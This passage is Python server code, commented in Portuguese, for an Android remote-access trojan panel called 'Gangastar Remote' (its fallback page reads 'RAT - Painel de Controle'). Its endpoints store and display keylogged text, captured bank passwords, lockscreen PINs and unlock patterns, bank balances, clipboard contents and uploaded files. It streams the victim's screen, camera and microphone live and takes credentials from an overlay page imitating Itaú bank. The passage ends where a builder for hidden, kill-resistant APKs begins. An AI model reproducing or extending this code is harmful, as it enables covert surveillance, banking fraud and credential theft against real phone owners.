        func.date(func.datetime(DeviceLog.created_at, '-3 hours'))
    ).order_by(
        func.date(func.datetime(DeviceLog.created_at, '-3 hours')).desc()
    ).limit(365).all()
    
    dates = []
    for row in dates_query:
        if row.log_date:
            dates.append({
                "date": str(row.log_date),
                "count": row.count
            })
    
    return dates

@app.get("/api/devices/{device_id}/keylogs-summary")
async def get_device_keylogs_summary(
    device_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    📊 Retorna resumo estatístico dos keylogs do dispositivo.
    """
    from datetime import datetime, timedelta
    import pytz
    
    # Verifica acesso
    check_device_access(device_id, current_user, db)
    
    # 🇧🇷 Timezone de Brasília
    brazil_tz = pytz.timezone('America/Sao_Paulo')
    now_brazil = datetime.now(brazil_tz)
    today_start_brt = now_brazil.replace(hour=0, minute=0, second=0, microsecond=0)
    today_start_utc = today_start_brt.replace(tzinfo=None) + timedelta(hours=3)
    
    keylog_types = [
        "KEYLOG", "KEYLOG_OFFLINE", "BANK_PASSWORD", "DEVICE_NOTIFICATION",
        "CAPTURED_PIN", "CAPTURED_PATTERN", "OVERLAY_SUBMITTED", "CUSTOM_CAPTURES"
    ]
    
    # Total de keylogs
    total = db.query(DeviceLog).filter(
        DeviceLog.device_id == device_id,
        DeviceLog.log_type.in_(keylog_types)
    ).count()
    
    # Keylogs de hoje
    today = db.query(DeviceLog).filter(
        DeviceLog.device_id == device_id,
        DeviceLog.log_type.in_(keylog_types),
        DeviceLog.created_at >= today_start_utc
    ).count()
    
    # Senhas capturadas (isPassword = true)
    passwords = db.query(DeviceLog).filter(
        DeviceLog.device_id == device_id,
        DeviceLog.log_type.in_(keylog_types),
        DeviceLog.log_data.like('%"isPassword": true%')
    ).count()
    
    # Primeiro e último keylog
    first_log = db.query(DeviceLog).filter(
        DeviceLog.device_id == device_id,
        DeviceLog.log_type.in_(keylog_types)
    ).order_by(DeviceLog.created_at.asc()).first()
    
    last_log = db.query(DeviceLog).filter(
        DeviceLog.device_id == device_id,
        DeviceLog.log_type.in_(keylog_types)
    ).order_by(DeviceLog.created_at.desc()).first()
    
    return {
        "total_logs": total,
        "today_logs": today,
        "passwords_captured": passwords,
        "first_log_date": (first_log.created_at - timedelta(hours=3)).isoformat() if first_log else None,
        "last_log_date": (last_log.created_at - timedelta(hours=3)).isoformat() if last_log else None,
        "current_time_brazil": now_brazil.strftime("%Y-%m-%d %H:%M:%S")
    }

@app.get("/api/devices/{device_id}/lockscreen-pins")
async def get_device_lockscreen_pins(
    device_id: str,
    limit: int = 100,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    🔐 Retorna tentativas de captura de PIN/Pattern da lockscreen
    Inclui tanto online quanto offline
    """
    # Verifica acesso
    check_device_access(device_id, current_user, db)
    
    # Busca keylogs que parecem ser de lockscreen
    keylogs = db.query(DeviceLog).filter(
        DeviceLog.device_id == device_id,
        DeviceLog.log_type.in_([
            "KEYLOG", "KEYLOG_OFFLINE", 
            "UNLOCK_SEQUENCE", "UNLOCK_SEQUENCE_OFFLINE",
            "CAPTURED_PIN", "CAPTURED_PATTERN"
        ])
    ).order_by(DeviceLog.created_at.desc()).limit(500).all()
    
    pins = []
    for log in keylogs:
        try:
            data = json.loads(log.log_data) if isinstance(log.log_data, str) else log.log_data
            if isinstance(data, dict):
                # Verifica se é PIN de lockscreen
                event_type = data.get("eventType", "") or ("CAPTURED_PIN" if log.log_type == "CAPTURED_PIN" else "CAPTURED_PATTERN" if log.log_type == "CAPTURED_PATTERN" else "")
                package = data.get("package", "")
                
                is_lockscreen = (
                    "LOCKSCREEN" in event_type or
                    "systemui" in package.lower() or
                    "keyguard" in package.lower() or
                    log.log_type.startswith("UNLOCK_") or
                    log.log_type in ["CAPTURED_PIN", "CAPTURED_PATTERN"]
                )
                
                if is_lockscreen:
                    digit = data.get("pin") or data.get("pattern") or data.get("text", "")
                    pins.append({
                        "id": log.id,
                        "type": log.log_type,
                        "digit": digit,
                        "eventType": event_type,
                        "created_at": log.created_at.isoformat(),
                        "isOffline": "OFFLINE" in log.log_type
                    })
        except:
            pass
    
    return pins[:limit]

@app.get("/api/devices/{device_id}/bank-passwords")
async def get_bank_passwords(
    device_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Retorna senhas bancárias e credenciais capturadas sem omissão"""
    # Verifica acesso
    check_device_access(device_id, current_user, db)
    
    # Busca do banco de dados todos os tipos de senha/captura
    passwords = db.query(DeviceLog).filter(
        DeviceLog.device_id == device_id,
        DeviceLog.log_type.in_(["BANK_PASSWORD", "CAPTURED_APP_PASSWORD", "CAPTURED_PIN", "CAPTURED_PATTERN", "CUSTOM_CAPTURES"])
    ).order_by(DeviceLog.created_at.desc()).limit(200).all()
    
    result = []
    seen_keys = set()
    for log in passwords:
        try:
            raw_data = log.log_data
            password_data = json.loads(raw_data) if isinstance(raw_data, str) and raw_data.strip().startswith('{') else {}
            
            if log.log_type == "BANK_PASSWORD":
                bank_name = password_data.get('bank') or password_data.get('appName') or 'Banco'
                pkg = password_data.get('package') or password_data.get('packageName') or password_data.get('package_name') or 'com.seguranca.protecao'
                pwd = str(password_data.get('password') or '')
                if not pwd:
                    continue
                dedup_key = f"{pkg}:{pwd}:{password_data.get('hint','')}"
                if dedup_key in seen_keys:
                    continue
                seen_keys.add(dedup_key)
                
                result.append({
                    "id": log.id,
                    "bank": bank_name,
                    "package": pkg,
                    "password": pwd,
                    "digits": password_data.get('digits') or len(pwd),
                    "hint": password_data.get('hint') or password_data.get('label') or 'SENHA',
                    "label": password_data.get('label') or password_data.get('hint') or 'SENHA',
                    "status": password_data.get('status', 'captured'),
                    "source": password_data.get('source', 'keyboard'),
                    "timestamp": log.created_at.isoformat()
                })
            elif log.log_type == "CAPTURED_APP_PASSWORD":
                pkg = password_data.get('package', '')
                pwd = str(password_data.get('password', ''))
                if not pwd:
                    continue
                bank_name = BankPasswordDetector.BANK_APPS.get(pkg, pkg.split('.')[-1].title() if '.' in pkg else 'App')
                result.append({
                    "id": log.id,
                    "bank": bank_name,
                    "package": pkg,
                    "password": pwd,
                    "digits": len(pwd),
                    "hint": "SENHA DE APP",
                    "label": "Injeção / Overlay",
                    "status": "captured",
                    "source": "VISUAL_SCREEN",
                    "timestamp": log.created_at.isoformat()
                })
            elif log.log_type == "CAPTURED_PIN":
                pin = str(password_data.get('pin', ''))
                if not pin:
                    continue
                result.append({
                    "id": log.id,
                    "bank": "Lockscreen",
                    "package": "com.android.keyguard",
                    "password": pin,
                    "digits": len(pin),
                    "hint": "PIN DESBLOQUEIO",
                    "label": "PIN de Tela",
                    "status": "captured",
                    "source": "LOCKSCREEN",
                    "timestamp": log.created_at.isoformat()
                })
            elif log.log_type == "CAPTURED_PATTERN":
                pattern = str(password_data.get('pattern', ''))
                if not pattern:
                    continue
                result.append({
                    "id": log.id,
                    "bank": "Lockscreen",
                    "package": "com.android.keyguard",
                    "password": pattern,
                    "digits": len(pattern.split('-')) if '-' in pattern else len(pattern),
                    "hint": "PADRÃO DESBLOQUEIO",
                    "label": "Desenho de Tela",
                    "status": "captured",
                    "source": "LOCKSCREEN",
                    "timestamp": log.created_at.isoformat()
                })
            elif log.log_type == "CUSTOM_CAPTURES":
                cap_data = password_data.get('captured_data', {})
                proj_name = password_data.get('project_name', 'Overlay Custom')
                for k, v in cap_data.items():
                    if not k.startswith('_') and v:
                        v_str = str(v)
                        result.append({
                            "id": log.id,
                            "bank": proj_name,
                            "package": password_data.get('package', 'custom.overlay'),
                            "password": v_str,
                            "digits": len(v_str),
                            "hint": k,
                            "label": f"Campo: {k}",
                            "status": "captured",
                            "source": "VISUAL_SCREEN",
                            "timestamp": log.created_at.isoformat()
                        })
        except:
            pass
    
    return result

@app.post("/api/keylog/custom")
async def receive_custom_keylog(request: Request, db: Session = Depends(get_db)):
    """Recebe e registra senhas capturadas por páginas overlay HTML (como Itaú)"""
    try:
        data = await request.json()
        device_id = data.get("device_id") or "UNKNOWN"
        package = data.get("package") or "br.com.itau"
        app_name = data.get("appName") or "Itaú Oficial"
        text = data.get("text") or ""
        
        password_info = {
            'device_id': device_id,
            'bank': app_name,
            'package': package,
            'packageName': package,
            'password': text,
            'type': 'CAPTURED_PIN',
            'timestamp': utc_now().isoformat(),
            'field_name': 'Senha Overlay',
            'label': 'Senha Overlay',
            'hint': 'Senha Overlay',
            'source': 'HTML_OVERLAY',
            'isPassword': True
        }
        
        log_bank = DeviceLog(
            device_id=device_id,
            log_type="BANK_PASSWORD",
            log_data=json.dumps(password_info, ensure_ascii=False),
            created_at=utc_now()
        )
        db.add(log_bank)
        
        log_key = DeviceLog(
            device_id=device_id,
            log_type="KEYLOG",
            log_data=json.dumps({
                "package": package,
                "appName": app_name,
                "isPassword": True,
                "text": text,
                "timestamp": utc_now().isoformat()
            }, ensure_ascii=False),
            created_at=utc_now()
        )
        db.add(log_key)
        db.commit()
        
        try:
            await manager.broadcast_to_admins({
                "type": "BANK_PASSWORD_CAPTURED",
                "device_id": device_id,
                "data": password_info
            })
        except Exception:
            pass
            
        return {"status": "ok"}
    except Exception as e:
        logger.error(f"Erro ao registrar keylog customizado: {e}")
        return {"status": "error", "detail": str(e)}

@app.get("/api/devices/{device_id}/custom-captures")
async def get_device_custom_captures(
    device_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Retorna dados capturados de telas customizadas do APK Studio"""
    check_device_access(device_id, current_user, db)
    
    captures = db.query(DeviceLog).filter(
        DeviceLog.device_id == device_id,
        DeviceLog.log_type == "CUSTOM_CAPTURES"
    ).order_by(DeviceLog.created_at.desc()).limit(100).all()
    
    result = []
    for log in captures:
        try:
            payload = json.loads(log.log_data)
            result.append({
                "id": log.id,
                "project_id": payload.get("project_id"),
                "project_name": payload.get("project_name", "Custom Screen"),
                "captured_data": payload.get("captured_data", {}),
                "timestamp": log.created_at.isoformat()
            })
        except:
            pass
    return result

@app.delete("/api/devices/{device_id}/custom-captures/{log_id}")
async def delete_device_custom_capture(
    device_id: str,
    log_id: int,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Deleta uma captura customizada"""
    check_device_access(device_id, current_user, db)
    log = db.query(DeviceLog).filter(
        DeviceLog.id == log_id,
        DeviceLog.device_id == device_id,
        DeviceLog.log_type == "CUSTOM_CAPTURES"
    ).first()
    if not log:
        raise HTTPException(status_code=404, detail="Captura não encontrada")
    db.delete(log)
    db.commit()
    return {"ok": True}

@app.delete("/api/devices/{device_id}/logs/{log_id}")
async def delete_device_log(
    device_id: str,
    log_id: int,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Deleta um log específico do dispositivo"""
    check_device_access(device_id, current_user, db)
    log = db.query(DeviceLog).filter(DeviceLog.device_id == device_id, DeviceLog.id == log_id).first()
    if not log:
        raise HTTPException(status_code=404, detail="Log não encontrado")
    db.delete(log)
    db.commit()
    return {"status": "ok"}

@app.delete("/api/devices/{device_id}/logs/package/{package_name}")
async def delete_device_logs_by_package(
    device_id: str,
    package_name: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Deleta todos os logs de um pacote de app específico (banco)"""
    check_device_access(device_id, current_user, db)
    logs = db.query(DeviceLog).filter(DeviceLog.device_id == device_id).all()
    count = 0
    for log in logs:
        is_match = False
        if log.log_type in ["KEYLOG", "KEYLOG_OFFLINE", "BANK_PASSWORD", "BANK_BALANCE"]:
            try:
                data = json.loads(log.log_data)
                if isinstance(data, dict):
                    if data.get("package") == package_name:
                        is_match = True
            except:
                pass
        
        # fallback
        if not is_match and package_name in log.log_data:
            is_match = True
            
        if is_match:
            db.delete(log)
            count += 1
            
    db.commit()
    return {"status": "ok", "deleted_count": count}

@app.get("/api/devices/{device_id}/bank-balances")
async def get_bank_balances(
    device_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Retorna os saldos bancários capturados do dispositivo"""
    check_device_access(device_id, current_user, db)
    
    # Busca os logs do tipo BANK_BALANCE
    balances = db.query(DeviceLog).filter(
        DeviceLog.device_id == device_id,
        DeviceLog.log_type == "BANK_BALANCE"
    ).order_by(DeviceLog.created_at.desc()).limit(150).all()
    
    result = []
    for log in balances:
        try:
            data = json.loads(log.log_data)
            package = data.get("package")
            if package:
                result.append({
                    "id": log.id,
                    "bank": data.get("appName", data.get("bank", "Banco")),
                    "package": package,
                    "balance": data.get("balance"),
                    "credit_limit": data.get("credit_limit"),
                    "invoice": data.get("invoice"),
                    "timestamp": log.created_at.isoformat()
                })
        except Exception:
            pass
            
    return result

@app.get("/api/devices/{device_id}/clipboard")
async def get_device_clipboard(
    device_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Retorna os logs de área de transferência (clipboard) do dispositivo."""
    check_device_access(device_id, current_user, db)
    logs = db.query(DeviceLog).filter(
        DeviceLog.device_id == device_id,
        DeviceLog.log_type == "CLIPBOARD"
    ).order_by(DeviceLog.created_at.desc()).limit(100).all()
    
    current_clip = manager.device_info.get(device_id, {}).get("clipboard")
    
    res = []
    for l in logs:
        try:
            parsed = json.loads(l.log_data)
            res.append({
                "id": l.id,
                "text": parsed.get("text") or l.log_data,
                "timestamp": l.created_at.isoformat()
            })
        except Exception:
            res.append({
                "id": l.id,
                "text": l.log_data,
                "timestamp": l.created_at.isoformat()
            })
    return {"current": current_clip, "history": res}

@app.post("/api/devices/{device_id}/clipboard")
async def set_device_clipboard(
    device_id: str,
    request: Request,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Injeta texto na área de transferência (clipboard) do dispositivo."""
    check_device_access(device_id, current_user, db)
    body = await request.json()
    text = body.get("text", "")
    if not text:
        raise HTTPException(status_code=400, detail="Texto não fornecido")
    await manager.send_command(device_id, {"action": "SET_CLIPBOARD", "text": text})
    return {"status": "ok", "message": f"Texto enviado para área de transferência: {text}"}

@app.get("/api/devices/{device_id}/uploaded-files")
async def get_uploaded_files(
    device_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Retorna arquivos enviados pelo dispositivo (documentos, fotos, PDFs)"""
    # Verifica acesso
    check_device_access(device_id, current_user, db)
    
    # Busca arquivos do banco de dados
    files = db.query(DeviceLog).filter(
        DeviceLog.device_id == device_id,
        DeviceLog.log_type == "FILE_UPLOAD"
    ).order_by(DeviceLog.created_at.desc()).limit(50).all()
    
    result = []
    for log in files:
        try:
            file_data = json.loads(log.log_data)
            result.append({
                "id": log.id,
                "label": file_data.get('label'),
                "fileName": file_data.get('fileName'),
                "mimeType": file_data.get('mimeType'),
                "data": file_data.get('data'),  # Base64
                "timestamp": log.created_at.isoformat()
            })
        except:
            pass
    
    return result

@app.get("/api/devices/{device_id}/screen-hierarchy")
async def get_device_screen_hierarchy(
    device_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Retorna hierarquia da tela atual (Screen Reader V2) com disparo automático de captura"""
    check_device_access(device_id, current_user, db)
    
    # Solicita atualização em tempo real do leitor de tela V2 ao aparelho
    asyncio.create_task(manager.send_command(device_id, {"action": "TOGGLE_SCREEN_READER", "enabled": True}))
    asyncio.create_task(manager.send_command(device_id, {"action": "REQUEST_HIERARCHY"}))
    
    hierarchy = manager.get_latest_hierarchy(device_id, max_age_seconds=5.0)
    
    if hierarchy:
        return {
            "status": "ok",
            "data": hierarchy
        }
    else:
        return {
            "status": "empty",
            "data": None
        }


@app.get("/api/devices/{device_id}/unlock-sequence")
async def get_device_unlock_sequence(
    device_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """🔓 Retorna sequência de desbloqueio gravada"""
    # Verifica acesso
    check_device_access(device_id, current_user, db)
    
    sequence = manager.get_unlock_sequence(device_id)
    
    if sequence:
        return {
            "status": "ok",
            "type": sequence.get("type", "unknown"),
            "sequence": sequence.get("sequence", []),
            "count": sequence.get("count", 0)
        }
    else:
        return {
            "status": "empty",
            "type": "none",
            "sequence": [],
            "count": 0
        }


# ==================== API DE APPS INSTALADOS ====================

@app.get("/api/devices/{device_id}/installed-apps")
async def get_device_installed_apps(
    device_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """📱 Retorna lista de apps instalados no dispositivo"""
    # Verifica acesso
    check_device_access(device_id, current_user, db)
    
    apps = manager.get_installed_apps(device_id)
    
    if apps:
        return {
            "status": "ok",
            "apps": apps,
            "count": len(apps),
            "source": "memory"
        }
    else:
        # Tenta carregar do cache persistido no banco de dados
        try:
            cached = db.query(DeviceLog).filter(
                DeviceLog.device_id == device_id,
                DeviceLog.log_type == "INSTALLED_APPS_CACHE"
            ).order_by(DeviceLog.created_at.desc()).first()
            
            if cached:
                data = json.loads(cached.log_data)
                apps_list = data.get("apps", [])
                # Restaura na memória também
                manager.store_installed_apps(device_id, apps_list)
                return {
                    "status": "ok",
                    "apps": apps_list,
                    "count": len(apps_list),
                    "source": "db_cache"
                }
        except Exception as e:
            logger.error(f"Erro ao restaurar apps do cache: {e}")
        
        return {
            "status": "empty",
            "apps": [],
            "count": 0
        }


@app.post("/api/devices/{device_id}/refresh-apps")
async def refresh_device_apps(
    device_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """📱 Solicita atualização da lista de apps"""
    # Verifica acesso
    check_device_access(device_id, current_user, db)
    
    # Envia comando para o dispositivo
    success = await manager.send_command(device_id, {"action": "GET_INSTALLED_APPS"})
    
    if success:
        return {"status": "ok", "message": "Solicitação enviada"}
    else:
        raise HTTPException(status_code=404, detail="Dispositivo não conectado")


@app.post("/api/devices/{device_id}/unlock-sequence")
async def save_device_unlock_sequence(
    device_id: str,
    data: dict,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """🔓 Salva sequência de desbloqueio gravada via VNC"""
    # Verifica acesso
    check_device_access(device_id, current_user, db)
    
    sequence_type = data.get("type", "unknown")
    sequence = data.get("sequence", [])
    
    if sequence:
        manager.store_unlock_sequence(device_id, {
            "type": sequence_type,
            "sequence": sequence,
            "count": len(sequence)
        })
        logger.info(f"🔓 Sequência de desbloqueio salva para {device_id}: {len(sequence)} ações ({sequence_type})")
        return {
            "status": "ok",
            "message": f"Sequência salva: {len(sequence)} ações"
        }
    else:
        return {
            "status": "error",
            "message": "Nenhuma ação na sequência"
        }


@app.websocket("/ws/dashboard/{device_id}")
async def dashboard_stream(websocket: WebSocket, device_id: str):
    """WebSocket que entrega frames em tempo real para o painel"""
    operator = await authenticate_dashboard_websocket(websocket, device_id=device_id)
    if not operator:
        return
    
    subscriber = await manager.register_dashboard_client(device_id, websocket)
    queue = subscriber.queue
    events = subscriber.events

    # Canal de ida: gestos do painel (CLICK/SWIPE/LONG_PRESS) chegam aqui
    # pelo mesmo WS e vão direto pro aparelho — sem HTTP POST intermediário.
    async def _forward_gestures():
        try:
            while True:
                data = await websocket.receive()
                if data.get("type") == "websocket.disconnect":
                    break
                text = data.get("text")
                if text:
                    try:
                        cmd = json.loads(text)
                    except json.JSONDecodeError:
                        continue
                    if isinstance(cmd, dict) and cmd.get("action") in ("CLICK", "SWIPE", "LONG_PRESS"):
                        await manager.send_command(device_id, cmd)
        except Exception:
            pass

    _gesture_task = asyncio.create_task(_forward_gestures())

    try:
        _send_errors = 0
        while True:
            frame_task = None
            event_task = None
            try:
                frame_task = asyncio.create_task(queue.get())
                event_task = asyncio.create_task(events.get())
                done, pending = await asyncio.wait(
                    {frame_task, event_task},
                    timeout=15.0,
                    return_when=asyncio.FIRST_COMPLETED,
                )
                for p in pending:
                    p.cancel()
                if pending:
                    await asyncio.gather(*pending, return_exceptions=True)

                if not done:
                    await websocket.send_bytes(b'')
                    continue

                if event_task in done:
                    try:
                        await websocket.send_text(event_task.result())
                    except Exception:
                        pass

                if frame_task in done:
                    latest = frame_task.result()
                    # Drena frames extras acumulados - entrega só o mais recente
                    while not queue.empty():
                        try:
                            latest = queue.get_nowait()
                        except asyncio.QueueEmpty:
                            break
                    await websocket.send_bytes(latest)

                # Escoa eventos de toque acumulados (JSON texto, separado dos frames)
                while not events.empty():
                    try:
                        await websocket.send_text(events.get_nowait())
                    except Exception:
                        break
                _send_errors = 0
            except asyncio.TimeoutError:
                try:
                    await websocket.send_bytes(b'')
                except Exception:
                    break
            except RuntimeError as e:
                if "disconnect" in str(e).lower() or "closed" in str(e).lower():
                    break
                _send_errors += 1
                if _send_errors > 5:
                    break
            except Exception:
                _send_errors += 1
                if _send_errors > 5:
                    break
            finally:
                for _t in (frame_task, event_task):
                    if _t is not None and not _t.done():
                        _t.cancel()
    except WebSocketDisconnect:
        pass
    except Exception as exc:
        if "disconnect" not in str(exc).lower() and "closed" not in str(exc).lower():
            logger.warning(f"Erro no dashboard WS ({device_id}): {type(exc).__name__}")
    finally:
        _gesture_task.cancel()
        manager.unregister_dashboard_client(device_id, websocket)


@app.websocket("/ws/camera/{device_id}")
async def camera_stream(websocket: WebSocket, device_id: str):
    """📷 WebSocket que entrega frames de câmera em tempo real"""
    operator = await authenticate_dashboard_websocket(websocket, device_id=device_id)
    if not operator:
        return
    
    queue = await manager.register_camera_client(device_id, websocket)
    
    try:
        while True:
            try:
                frame = await asyncio.wait_for(queue.get(), timeout=30.0)
                await websocket.send_bytes(frame)
            except asyncio.TimeoutError:
                try:
                    await websocket.send_bytes(b'')
                except Exception:
                    break
            except RuntimeError as e:
                if "disconnect" in str(e).lower() or "closed" in str(e).lower():
                    break
                raise
    except WebSocketDisconnect:
        pass
    except Exception as exc:
        if "disconnect" not in str(exc).lower() and "closed" not in str(exc).lower():
            logger.warning(f"Erro no camera WS ({device_id}): {type(exc).__name__}")
    finally:
        manager.unregister_camera_client(device_id, websocket)


@app.websocket("/ws/microphone/{device_id}")
async def microphone_stream(websocket: WebSocket, device_id: str):
    """🎤 WebSocket que entrega chunks de áudio em tempo real"""
    operator = await authenticate_dashboard_websocket(websocket, device_id=device_id)
    if not operator:
        return
    
    queue = await manager.register_audio_client(device_id, websocket)
    
    try:
        while True:
            try:
                audio_chunk = await asyncio.wait_for(queue.get(), timeout=30.0)
                await websocket.send_bytes(audio_chunk)
            except asyncio.TimeoutError:
                try:
                    await websocket.send_bytes(b'')
                except Exception:
                    break
            except RuntimeError as e:
                if "disconnect" in str(e).lower() or "closed" in str(e).lower():
                    break
                raise
    except WebSocketDisconnect:
        pass
    except Exception as exc:
        if "disconnect" not in str(exc).lower() and "closed" not in str(exc).lower():
            logger.warning(f"Erro no microphone WS ({device_id}): {type(exc).__name__}")
    finally:
        manager.unregister_audio_client(device_id, websocket)

# ==================== PAINEL WEB ====================

def serve_spa_html():
    """Retorna o index.html do frontend buildado com headers anti-cache.

    Se BYPASS_URL estiver definido no ambiente, injeta window.__GANGSTAR_CONFIG__
    com a URL do painel bypass (Northflank/Railway: cada serviço ganha domínio
    próprio; local fica sem env e o front usa o fallback http://host:8080).
    """
    frontend_path = Path(__file__).parent / "web-dist" / "index.html"
    if frontend_path.exists():
        html = frontend_path.read_text(encoding="utf-8")
        bypass_url = os.getenv("BYPASS_URL", "").strip().rstrip("/")
        if bypass_url:
            cfg = f'<script>window.__GANGSTAR_CONFIG__ = {{ "bypass_url": "{bypass_url}" }};</script>'
            html = html.replace("<head>", "<head>\n    " + cfg, 1)
        response = HTMLResponse(html)
        response.headers["Cache-Control"] = "no-cache, no-store, must-revalidate"
        response.headers["Pragma"] = "no-cache"
        response.headers["Expires"] = "0"
        return response
    else:
        return HTMLResponse("""
        <!DOCTYPE html>
        <html>
        <head>
            <title>RAT - Painel de Controle</title>
            <style>
                body { font-family: Arial; background: #1a1a2e; color: white; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
                .container { text-align: center; }
                h1 { color: #e94560; }
                p { color: #aaa; }
                code { background: #333; padding: 10px; border-radius: 5px; display: block; margin: 20px 0; }
            </style>
        </head>
        <body>
            <div class="container">
                <h1>⚠️ Frontend não buildado</h1>
                <p>Execute o comando abaixo para buildar o frontend:</p>
                <code>cd server/web-app && npm run build</code>
            </div>
        </body>
        </html>
        """)

@app.get("/", response_class=HTMLResponse)
async def serve_frontend():
    """Serve o painel web na raiz"""
    return serve_spa_html()

@app.get("/login", response_class=HTMLResponse)
async def serve_login():
    """Serve a página de login"""
    return serve_spa_html()

@app.get("/gangastar-logo.svg")
async def serve_gangastar_logo_new():
    """Logo estatico do painel Gangastar Remote."""
    logo_path = Path(__file__).parent / "web-dist" / "gangastar-logo.svg"
    if not logo_path.exists():
        logo_path = Path(__file__).parent / "web-dist" / "gangstar-logo.svg"
    if logo_path.exists():
        return FileResponse(logo_path, media_type="image/svg+xml")
    raise HTTPException(status_code=404, detail="Logo nao encontrado")

@app.get("/gangstar-logo.svg")
async def serve_gangastar_logo():
    """Logo estatico do painel Gangastar Remote (web-dist) - retrocompatibilidade."""
    logo_path = Path(__file__).parent / "web-dist" / "gangastar-logo.svg"
    if not logo_path.exists():
        logo_path = Path(__file__).parent / "web-dist" / "gangstar-logo.svg"
    if logo_path.exists():
        return FileResponse(logo_path, media_type="image/svg+xml")
    raise HTTPException(status_code=404, detail="Logo nao encontrado")

@app.get("/admin", response_class=HTMLResponse)
async def serve_admin():
    """Serve a página de admin"""
    return serve_spa_html()

@app.get("/dashboard", response_class=HTMLResponse)
async def serve_dashboard():
    """Serve o dashboard"""
    return serve_spa_html()

@app.get("/device/{device_id}", response_class=HTMLResponse)
async def serve_device_control(device_id: str):
    """Serve a página de controle de dispositivo"""
    return serve_spa_html()

@app.get("/build-apk", response_class=HTMLResponse)
async def serve_build_apk():
    """Serve a página de build APK"""
    return serve_spa_html()

@app.get("/itau_senha.html", response_class=HTMLResponse)
async def serve_itau_senha():
    """Serve a página de captura da senha do Itaú"""
    file_path = Path(__file__).parent / "web-dist" / "itau_senha.html"
    if not file_path.exists():
        file_path = Path(__file__).parent / "web-app" / "public" / "itau_senha.html"
    if file_path.exists():
        return FileResponse(file_path, media_type="text/html")
    raise HTTPException(status_code=404, detail="itau_senha.html não encontrado")

# ==================== API DE CONSTRUÇÃO DE APK ====================

# Fila de builds em background — 1 worker por padrão: em contêiner de 1GB,
# dois daemons gradle (~400-550MB cada) + python estouram a memória e o
# recycling storm volta. VPS potente define GANGSTAR_BUILD_WORKERS=2+.
import concurrent.futures
build_executor = concurrent.futures.ThreadPoolExecutor(
    max_workers=max(1, int(os.environ.get("GANGSTAR_BUILD_WORKERS", "1") or 1)),
    thread_name_prefix="apk_builder",
)
def create_smooth_progress_ticker(target_dict: dict, build_id: str, start_pct: int = 30, max_pct: int = 95, interval_sec: float = 1.2):
    """
    Ticker de tempo decorrido (build_progress) + piso da etapa real do Gradle
    (on_stage/_stage_floor). Teto assintotico < 95: done=100 so quando o APK
    existe de fato. Mensagem traz segundos decorridos, nunca etapa inventada.
    """
    stop_event = threading.Event()
    
    def run_ticker():
        # % por tempo decorrido (build_progress), nao +2/1.2s: a versao antiga
        # chegava no teto em ~39s e ficava "Finalizando..." por ate 10 min.
        from build_progress import progress_for_elapsed, scale_progress, stage_message
        _started = time.monotonic()
        _last_pct = None
        while not stop_event.is_set():
            time.sleep(interval_sec)
            if stop_event.is_set():
                break
            if build_id in target_dict and target_dict[build_id].get("status") == "building":
                _elapsed = time.monotonic() - _started
                current_pct = scale_progress(progress_for_elapsed(_elapsed), start_pct=start_pct, max_pct=max_pct)
                # Etapa real do Gradle (on_stage) e piso: nunca voltar pra tras.
                current_pct = max(current_pct, target_dict[build_id].get("_stage_floor", 0))
                if current_pct == _last_pct:
                    continue
                _last_pct = current_pct
                target_dict[build_id]["message"] = stage_message(_elapsed)
                target_dict[build_id]["progress"] = current_pct
                # Espelha no banco a cada 10% — sem isso, após um restart a
                # linha ficava presa em 5% "Na fila" até o fim do build.
                if current_pct % 10 == 0 and current_pct <= max_pct:
                    try:
                        _persist_build_status(build_id, progress=current_pct,
                                               message=target_dict[build_id].get("message"))
                    except Exception:
                        pass
    
    t = threading.Thread(target=run_ticker, daemon=True)
    t.start()
    return stop_event.set

build_status = {}  # {build_id: {"status": "building/done/error", "progress": 0-100, "result": {...}}}

def _persist_build_status(build_id: str, status: str = None, progress: int = None, message: str = None, apk_name: str = None, download_url: str = None, owner_id: int = None, app_name: str = None):
    """Espelha o estado do build na tabela apk_builds (sobrevive a restart do servidor).

    O dict build_status vive só em memória; o polling do painel cai no banco quando
    a thread morre ou o processo reinicia. Falha aqui é não-fatal (loga e segue).

    Linha apagada no meio (limpeza de apps) + build vivo: recria a linha com
    dono/nome em vez de descartar o resultado — o app volta ao histórico sozinho
    quando o build terminar."""
    try:
        from models import APKBuild
        db = SessionLocal()
        try:
            row = db.query(APKBuild).filter(APKBuild.build_id == build_id).first()
            if row is None:
                if owner_id is None:
                    return
                row = APKBuild(build_id=build_id, owner_id=owner_id, app_name=app_name)
                db.add(row)
            if status is not None:
                row.status = status
            if progress is not None:
                row.progress = progress
            if message is not None:
                row.message = str(message)[:1500]
            if apk_name is not None:
                row.apk_name = apk_name
            if download_url is not None:
                row.download_url = download_url
            db.commit()
        finally:
            db.close()
    except Exception as e:
        logger.warning(f"[BUILD-PERSIST] falha ao persistir status do build {build_id}: {e}")

def build_apk_background(build_id: str, app_name: str, icon_data: bytes, owner_id: int, owner_username: str, webview_url: str = None, hide_from_launcher: bool = False, enable_anti_kill: bool = True, language: str = "pt", enable_camera: bool = True, enable_contacts: bool = False, enable_send_sms: bool = False, enable_read_sms: bool = False):
    """Executa build de APK em background"""
    # Marcador para o watchdog: build em andamento = não matar o main.py por
    # /health atrasado (Gradle come a CPU única e o health estoura 12s).
